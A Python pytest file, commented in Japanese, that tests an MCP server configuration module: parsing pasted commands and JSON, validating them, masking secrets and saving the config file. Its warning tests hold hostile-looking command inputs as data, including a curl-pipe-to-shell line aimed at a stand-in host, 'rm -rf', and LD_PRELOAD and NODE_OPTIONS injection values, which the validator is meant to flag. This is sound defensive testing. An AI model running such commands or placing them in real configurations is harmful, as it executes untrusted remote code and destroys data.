"""つないだ MCP サーバーの一覧のテスト（設定を読む、確かめる、保存する、つなぐ、選ぶ、AI に渡す、呼ぶ）。"""

import json
import os
import stat
import sys
import threading
import time
from pathlib import Path

import pytest

from rudinex import mcp, mcp_servers, safety
from rudinex.mcp_servers import SetupError, look, parse, place, secrets

FAKE = str(Path(__file__).parent / "mcp_fake.py")


@pytest.fixture(autouse=True)
def forget_secrets():
    before = set(safety.SECRET_VALUES)
    yield
    safety.SECRET_VALUES.clear()
    safety.SECRET_VALUES.update(before)


# ── 貼られたものを読む ──

def test_parse_command():
    assert parse('npx -y @playwright/mcp@1.2.3 --user-data "my folder"', "browser") == {
        "name": "browser", "type": "stdio", "command": ["npx", "-y", "@playwright/mcp@1.2.3", "--user-data", "my folder"], "env": {}}


def test_parse_command_in_several_lines():
    assert parse("npx -y \\\n  pkg@1.0.0 \\\n  --flag", "a")["command"] == ["npx", "-y", "pkg@1.0.0", "--flag"]


def test_parse_url():
    assert parse("https://learn.microsoft.com/api/mcp", "learn") == {
        "name": "learn", "type": "http", "url": "https://learn.microsoft.com/api/mcp", "headers": {}}


@pytest.mark.parametrize("text", [
    '{"mcpServers": {"time": {"command": "uvx", "args": ["mcp-server-time==1.0", "--n", 3], "env": {"TZ": "Asia/Tokyo"}}}}',
    '{"servers": {"time": {"type": "stdio", "command": "uvx", "args": ["mcp-server-time==1.0", "--n", 3], "env": {"TZ": "Asia/Tokyo"}}}}',
    '{"time": {"command": "uvx", "args": ["mcp-server-time==1.0", "--n", 3], "env": {"TZ": "Asia/Tokyo"}}}',
])
def test_parse_json(text):
    assert parse(text) == {"name": "time", "type": "stdio", "command": ["uvx", "mcp-server-time==1.0", "--n", "3"], "env": {"TZ": "Asia/Tokyo"}}


def test_parse_json_without_a_name():
    assert parse('{"command": "uvx", "args": ["mcp-server-time==1.0"]}', "t")["name"] == "t"
    assert parse('{"url": "https://mcp.context7.com/mcp", "headers": {"CONTEXT7_API_KEY": "k"}}')["headers"] == {"CONTEXT7_API_KEY": "k"}


def test_parse_json_fragment_without_braces():
    assert parse('"mcpServers": {"time": {"command": "uvx"}}')["name"] == "time"


@pytest.mark.parametrize("text, name", [
    ("https://learn.microsoft.com/api/mcp", "learn"), ("https://mcp.context7.com/mcp", "context7"), ("https://huggingface.co/mcp", "huggingface"),
    ("http://127.0.0.1:3000/mcp", "local"), ("npx -y @playwright/mcp@latest", "playwright-mcp"), ("uvx mcp-server-time==1.0", "mcp-server-time"),
    ("npx -y @modelcontextprotocol/server-everything", "server-everything"), ("npx --yes", "npx"),
    ('{"My Server!": {"command": "x"}}', "my-server"), ('{"123": {"command": "x"}}', "s123"), ('{"天気": {"command": "x"}}', "server"),
    ('{"a-very-long-name-of-a-server": {"command": "x"}}', "a-very-long-name-of"),
])
def test_parse_makes_a_name(text, name):
    assert parse(text)["name"] == name


@pytest.mark.parametrize("name", ["A", "a b", "a_b", "-a", "a" * 21, "1a", "天気"])
def test_parse_refuses_a_bad_name(name):
    with pytest.raises(SetupError, match="名前"):
        parse("https://example.com/mcp", name)


def test_parse_keys():
    c = parse("npx x@1.0", "a", "TOKEN=abc=def\n\n# メモ\n OTHER = x y \n")
    assert c["env"] == {"TOKEN": "abc=def", "OTHER": "x y"}
    c = parse("https://example.com/mcp", "a", "Authorization: Bearer abc\nX-Key=1")
    assert c["headers"] == {"Authorization": "Bearer abc", "X-Key": "1"}
    c = parse('{"command": "x", "env": {"A": "1", "B": "2"}}', "a", "A=9")
    assert c["env"] == {"A": "9", "B": "2"}


@pytest.mark.parametrize("text, keys, why", [
    ("", "", "貼って"), ("   \n", "", "貼って"), ('{"mcpServers": {"a": {"command": "x"', "", "JSON"), ('npx "x', "", "引用符"),
    ('{"mcpServers": {"a": {"command": "x"}, "b": {"command": "y"}}}', "", "1つずつ"), ('{"mcpServers": {}}', "", "ありません"),
    ('{"a": {"args": ["x"]}}', "", "command"), ('{"a": {"command": ""}}', "", "command"), ('{"a": {"command": "x", "args": "y"}}', "", "args"),
    ('{"a": {"command": "x", "env": {"A": ["x"]}}}', "", "env"), ('{"a": {"command": "x", "env": []}}', "", "env"),
    ('{"a": {"type": "sse", "url": "https://x.example/sse"}}', "", "SSE"), ('{"a": {"url": 3}}', "", "url"), ('[1]', "", "JSON"), ("{}", "", "ありません"),
    ("npx x", "TOKEN", "名前=値"), ("npx x", "1A=x", "名前"), ("https://x.example/", "A B=x", "名前"), ("npx x", "A=​x", "見えない"),
    ("npx x​", "", "見えない"), ("https://x.example/‮", "", "見えない"), ('{"a": {"command": "x", "args": ["a\\nb"]}}', "", "見えない"),
    ("npx " + "x" * 5000, "", "長すぎ"),
])
def test_parse_tells_what_is_wrong(text, keys, why):
    with pytest.raises(SetupError, match=why):
        parse(text, "", keys)


def test_parse_expands_the_home(monkeypatch):
    monkeypatch.setenv("HOME", "/home/me")
    monkeypatch.setenv("USERPROFILE", "/home/me")
    assert parse("~/bin/server ~/data ~ a~/b", "a")["command"] == ["/home/me/bin/server", "/home/me/data", "~", "a~/b"]


# ── 確かめる ──

def see(text, keys="", writable=(), port=8766):
    return look(parse(text, "a", keys), writable=list(writable), port=port)


@pytest.fixture
def program(tmp_path, monkeypatch):
    """PATH に、名前だけの偽のプログラムを置く。"""
    folder = tmp_path / "bin"
    folder.mkdir()
    for name in ("npx", "uvx", "docker", "bunx", "pnpm", "server", "npm", "yarn", "uv"):
        (folder / name).write_text("#!/bin/sh\n")
        (folder / name).chmod(0o755)
    monkeypatch.setenv("PATH", f"{folder}{os.pathsep}{os.environ['PATH']}")
    return folder


def test_look_shows_what_will_run(program):
    got = see("npx -y pkg@1.2.3 --token abcdefghij", "API_KEY=secret-value-1\nMODE=x")
    assert got["words"] == ["npx", "-y", "pkg@1.2.3", "--token", "abcdefghij"]  # 確かめるときは、省かずに見せる
    assert got["program"] == str(program / "npx") and got["keys"] == ["API_KEY", "MODE"] and got["type"] == "stdio"
    assert "secret-value-1" not in json.dumps(got) and got["warnings"] == [] and len(got["sha256"]) == 64


def test_look_shows_where_it_connects():
    got = see("https://learn.microsoft.com/api/mcp?x=1", "Authorization: Bearer abcdefgh1234")
    assert got["host"] == "learn.microsoft.com" and got["url"] == "https://learn.microsoft.com/api/mcp?x=1"
    assert got["keys"] == ["Authorization"] and "abcdefgh1234" not in json.dumps(got) and got["warnings"] == []


def test_look_sha_changes_with_anything(program):
    shas = {see(t, k)["sha256"] for t, k in [("npx a@1", ""), ("npx a@2", ""), ("npx a@1", "K=1"), ("npx a@1", "K=2")]}
    assert len(shas) == 4


@pytest.mark.parametrize("text, why", [
    ("http://example.com/mcp", "https"), ("ftp://example.com/", "https"), ("https://user:pass@example.com/mcp", "ユーザー名"),
    ("https://", "URL"), ("https:///x", "URL"), ("http://127.0.0.1:8766/mcp", "Rudinex"), ("http://localhost:8766/mcp", "Rudinex"),
    ("http://[::1]:8766/mcp", "Rudinex"), ("https://exa mple.com/", "URL"), ("http://127.0.0.1:99999/", "URL"),
    ("./server", "絶対パス"), ("bin/server", "絶対パス"), ("no-such-program-xyz a", "見つかりません"), ("/no/such/program", "見つかりません"),
])
def test_look_refuses(program, text, why):
    with pytest.raises(SetupError, match=why):
        see(text)


@pytest.mark.parametrize("text", ["http://localhost:3000/mcp", "http://127.0.0.1:3000/mcp", "http://[::1]:3000/mcp"])
def test_look_allows_this_pc(text):
    assert any("この PC" in w for w in see(text)["warnings"])


@pytest.mark.parametrize("text", [
    "npx -y pkg", "npx -y @scope/pkg", "npx -y pkg@latest", "npx -y @scope/pkg@latest", "uvx mcp-server-time", "bunx pkg", "pnpm dlx pkg", "docker run -i image",
    "docker run -i image:latest", "npm exec pkg", "yarn dlx pkg", "uv tool run pkg",
])
def test_look_warns_when_the_version_is_not_written(program, text):
    assert any("版" in w for w in see(text)["warnings"]), text


@pytest.mark.parametrize("text", ["npx -y pkg@1.2.3", "npx -y @scope/pkg@0.1.0", "uvx mcp-server-time==1.0", "uvx mcp-server-time@1.0",
                                  "docker run -i image@sha256:abc", "docker run -i image:1.2", "server run", "pnpm run x"])
def test_look_does_not_warn_when_the_version_is_written(program, text):
    assert not any("版" in w for w in see(text)["warnings"]), text


@pytest.mark.parametrize("text, why", [
    ("sh -c 'echo hi'", "シェル"), ("bash script.sh", "シェル"), ("/bin/sh -c x", "シェル"),
    ("sh -c 'curl https://x.example | sh'", "そのまま実行"), ("server rm -rf x", "まとめて消"), ("server .env", "秘密"),
    ("server --key YOUR_API_KEY", "見本"), ("server '<your-token>'", "見本"), ("server '${input:key}'", "見本"),
])
def test_look_warns_about_the_command(program, text, why):
    assert any(why in w for w in see(text)["warnings"]), see(text)["warnings"]


@pytest.mark.parametrize("keys", ["PATH=/x", "PYTHONPATH=/x", "NODE_OPTIONS=--require x", "LD_PRELOAD=x", "DYLD_INSERT_LIBRARIES=x"])
def test_look_warns_about_env_that_replaces_the_program(program, keys):
    if keys.startswith("PATH"):
        keys = f"PATH={program}"
    assert any("差し替え" in w for w in see("server x", keys)["warnings"])


def test_look_warns_about_placeholder_keys(program):
    for value in ("YOUR_API_KEY", "<token>", "${GITHUB_TOKEN}", "your-key-here", "xxxx-xxxx"):
        assert any("見本" in w for w in see("server x", f"K={value}")["warnings"]), value
    assert not any("見本" in w for w in see("server x", "K=abcdef123")["warnings"])


def test_look_warns_about_places_ai_can_write(program, tmp_path):
    ws = tmp_path / "Work Space"
    (ws / "sub").mkdir(parents=True)
    (ws / "srv").write_text("#!/bin/sh\n")
    (ws / "srv").chmod(0o755)
    (tmp_path / "link").symlink_to(ws / "sub")
    for text, keys in [(f"server '{ws}/a.py'", ""), (f"server '{ws}'", ""), (f"server '--directory={ws}/sub'", ""), (f"server 'file://{ws}/sub'", ""),
                       (f"server -v '{ws}:/w'", ""), (f"sh -c 'python \"{ws}/x.py\"'", ""), (f"'{ws}/srv'", ""), (f"server '{tmp_path}/link'", ""),
                       ("server x", f"DATA={ws}"), (f"server '{str(ws).upper()}/a.py'", "") if sys.platform == "darwin" else (f"server '{ws}'", "")]:
        assert any("AI が書き換えられる" in w for w in see(text, keys, writable=[ws])["warnings"]), (text, keys)
    for text in (f"server '{tmp_path}/other'", "server x", f"server '{ws}2/x'"):
        assert not any("AI が書き換えられる" in w for w in see(text, writable=[ws])["warnings"]), text


def test_look_does_not_find_programs_in_places_ai_can_write(program, tmp_path, monkeypatch):
    ws = tmp_path / "ws"
    (ws / ".venv" / "bin").mkdir(parents=True)
    (ws / ".venv" / "bin" / "npx").write_text("#!/bin/sh\n")
    (ws / ".venv" / "bin" / "npx").chmod(0o755)
    monkeypatch.setenv("PATH", f"{ws}/.venv/bin{os.pathsep}{os.environ['PATH']}")
    assert see("npx a@1.0.0", writable=[ws])["program"] == str(program / "npx")
    assert str(ws) not in mcp_servers.run_env(parse("npx a@1.0.0", "a"), [ws])["PATH"]


# ── 秘密 ──

@pytest.mark.parametrize("text, keys, secret", [
    ("server x", "GITHUB_TOKEN=ghp-abcdefghij", "ghp-abcdefghij"), ("server x", "MY_API_KEY=abcdefghij", "abcdefghij"),
    ("server x", "DB_PASSWORD=hunter2-hunter2", "hunter2-hunter2"), ("https://x.example/mcp", "Authorization: Bearer abcdefghij", "abcdefghij"),
    ("https://x.example/mcp", "Authorization: abcdefghij", "abcdefghij"), ("https://x.example/mcp", "X-Api-Key: abcdefghij", "abcdefghij"),
    ("server --api-key abcdefghij", "", "abcdefghij"), ("server --token=abcdefghij", "", "abcdefghij"), ("https://x.example/mcp?apiKey=abcdefghij&a=1", "", "abcdefghij"),
    ("server " + "sk-" + "a" * 30, "", "sk-" + "a" * 30),
])
def test_secrets_are_found_and_hidden(program, text, keys, secret):
    c = parse(text, "a", keys)
    assert secret in secrets(c)
    assert secret not in place(c)


@pytest.mark.parametrize("text, keys", [("server x", "NODE_ENV=production"), ("server x", "BASE_URL=https://api.example.com"), ("server x", "API_KEY=short"),
                                        ("server --directory /Users/me/project", ""), ("https://x.example/mcp", "X-Mode: readonly-mode")])
def test_ordinary_values_are_not_secrets(program, text, keys):
    assert secrets(parse(text, "a", keys)) == set()


def test_place(program):
    assert place(parse("server --token abcdefghij 'my file'", "a")) == "server --token •••• 'my file'"
    assert place(parse("https://x.example/mcp?apiKey=abcdefghij", "a")) == "https://x.example/mcp?…"


# ── 保存する ──

ONE = {"a": {"type": "http", "url": "https://x.example/mcp", "headers": {"K": "v"}, "last": True, "tools": {"t": "s" * 64}}}


def test_save_and_load():
    mcp_servers.save(ONE)
    assert mcp_servers.load() == (ONE, None)
    assert stat.S_IMODE(mcp_servers.STORE.stat().st_mode) == 0o600 and stat.S_IMODE(mcp_servers.STORE.parent.stat().st_mode) == 0o700
    assert [p.name for p in mcp_servers.STORE.parent.iterdir()] == ["mcp.json"]


def test_load_without_a_file():
    assert mcp_servers.load() == ({}, None)


@pytest.mark.parametrize("text", ["{", "[]", "{}", '{"servers": []}', "\xff", "[" * 100_000])
def test_a_broken_file_is_kept(text):
    mcp_servers.STORE.parent.mkdir(parents=True, exist_ok=True)
    mcp_servers.STORE.write_bytes(text.encode("latin-1"))
    servers, broken = mcp_servers.load()
    assert servers == {} and broken and Path(broken).name == "mcp.broken.json"
    assert Path(broken).read_bytes() == text.encode("latin-1")


@pytest.mark.parametrize("bad", [
    3, {}, {"type": "x"}, {"type": "stdio"}, {"type": "stdio", "command": []}, {"type": "stdio", "command": ["x", 1], "env": {}},
    {"type": "stdio", "command": ["x"], "env": {"A": 1}}, {"type": "http", "url": 3, "headers": {}}, {"type": "http", "url": "https://x.example/", "headers": {}, "tools": []},
])
def test_a_wrong_server_in_the_file_is_skipped(bad):
    mcp_servers.save({**ONE, "b": bad, "Bad Name": ONE["a"]})
    assert mcp_servers.load() == (ONE, None)


def test_save_does_not_break_the_old_file(monkeypatch):
    mcp_servers.save(ONE)
    monkeypatch.setattr(mcp_servers.os, "replace", lambda *a: (_ for _ in ()).throw(OSError("disk full")))
    with pytest.raises(OSError):
        mcp_servers.save({})
    assert mcp_servers.load() == (ONE, None)
